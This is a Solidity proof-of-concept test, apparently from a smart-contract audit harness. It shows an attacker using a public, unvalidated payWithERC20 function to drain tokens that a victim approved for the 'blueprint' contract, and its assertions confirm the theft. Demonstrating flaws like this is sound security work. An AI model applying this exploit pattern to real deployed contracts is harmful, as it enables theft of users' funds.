// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Victim holds tokens and approves the blueprint (normal setup).
        // mockToken is deliberately NOT added as a configured payment address.
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        // Attacker abuses the public, unvalidated payWithERC20 to pull victim's funds.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not gain");
        assertEq(mockToken.balanceOf(victim), 0, "victim did not lose");
    }
}
